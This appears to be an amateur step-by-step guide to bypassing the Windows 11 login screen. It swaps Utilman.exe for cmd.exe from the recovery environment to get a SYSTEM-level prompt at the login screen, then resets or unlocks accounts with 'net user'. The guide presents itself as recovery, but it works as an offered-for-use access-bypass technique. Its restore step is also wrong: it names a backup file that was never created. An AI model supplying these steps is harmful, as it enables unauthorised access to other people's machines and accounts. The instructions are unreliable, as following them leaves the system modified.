## BYPASSING WINDOW 11 LOGIN SCREEN
we will recover window 11 using Windows Recovery Environment **(WinRE)**
### Step 1: Boot into WinRE  
On window 11 login screen  
.Hold shift key  
.while holdind shift key Click power botton and then select **Restart**  

The system will boot and present you with winRE menu
>Navigate to **troubleshoot>Advanced Options>command prompt**  
### STEP 2: Identfy the main OS drive
Make sure winRE is running in disk C 

In command prompt type
>*diskpart*  

and then press enter.  
then type
>*list volume*  

and press enter. we need to look for disk C:  
to leave diskpart type  
>exit  

### Step 3: creating a backup of Utilman.exe  
*easy to access* icon in a login screen executes a program called utilman.exe.  
Firstly lets rename original file using *ren*.  
in command prompt type  
>ren C:\Windows\System32\Utilman.exe Utilman.bak  

### Step 4: Replacing Utilman.bak with command prompt  
we will overwrite utilman.exe using executable cmd.exe  
type
>copy C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe  

if asked to overwrite the existing system pres yes and then enter  
### Step 5: Gaining administrative control  
reboot the computer to return to login screen by typing   
>wpeutil reboot  

in the login screen type easy to access icon. This will execute cmd.exe and open command prompt with system level preveleges.  
From here you can perform administrative commands.  
#### to unlock locked account use command  
>net user < username> /active:yes  

#### to reset forgoten password use command 
>net user < username> *  

### Step 6: Restoring the system
After gaining access it is important to restore the system to original state.  
.login with the unlocked account  
.open command prompt as administrator  
delete the modified file and restore the original backup by typing  
>del C:\Windows\System32\Utilman.exe  

>ren C:\Windows\System32\Utilman1.exe Utilman.exe.  

# done! 
written by ___sUdO3.



